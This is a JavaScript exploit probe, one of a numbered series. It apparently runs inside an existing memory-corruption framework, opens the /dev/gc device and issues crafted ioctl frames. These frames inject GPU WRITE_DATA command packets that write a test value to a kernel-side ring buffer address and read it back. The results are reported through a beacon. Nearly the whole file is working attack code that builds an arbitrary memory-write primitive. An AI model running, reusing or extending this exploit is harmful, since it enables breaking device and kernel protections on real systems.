// probe344 — last GC write variant: WRITE_DATA with ENGINE_SEL=1.
// control = DST_SEL(5)<<8 | WR_CONFIRM | ENGINE_SEL(1)<<30 = 0x40100500
// (engine_sel 0 = ME was probe321/322, 2 = the driver's 0x80000800 was probe323).
// Target ring[0] at 0xf800044000 (proven mapped, reads 0xc0023f00), with the
// flush read before the close so the injection actually executes.
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
const VA_LO = 0x00044000, VA_HI = 0x000000f8;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let before = 0, wr = -2, fl = -2, cl = -2, cp = -2, after = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframe() {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, VA_LO);
  write32(F + 0x14, VA_HI);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function writeframe() {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x40100500); // dst_sel=5 memory | confirm | engine_sel=1
  write32(F + 0x0c, VA_LO);
  write32(F + 0x10, VA_HI);
  write32(F + 0x14, 0xdeadbeef);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    copyframe();
    return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy0' },
            { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read0' },
            { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  writeframe();
  const calls = [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'write' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }];
  copyframe();
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy1' });
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read1' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { before = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  wr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  fl = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  cl = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
  cp = v[4] === null ? -2 : Number(BigInt.asIntN(64, v[4]));
  after = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P344', `fd=${fd}|before=${h(before)}|write=${wr},${fl},${cl},${cp}|after=${h(after)}|e${e}`);
}
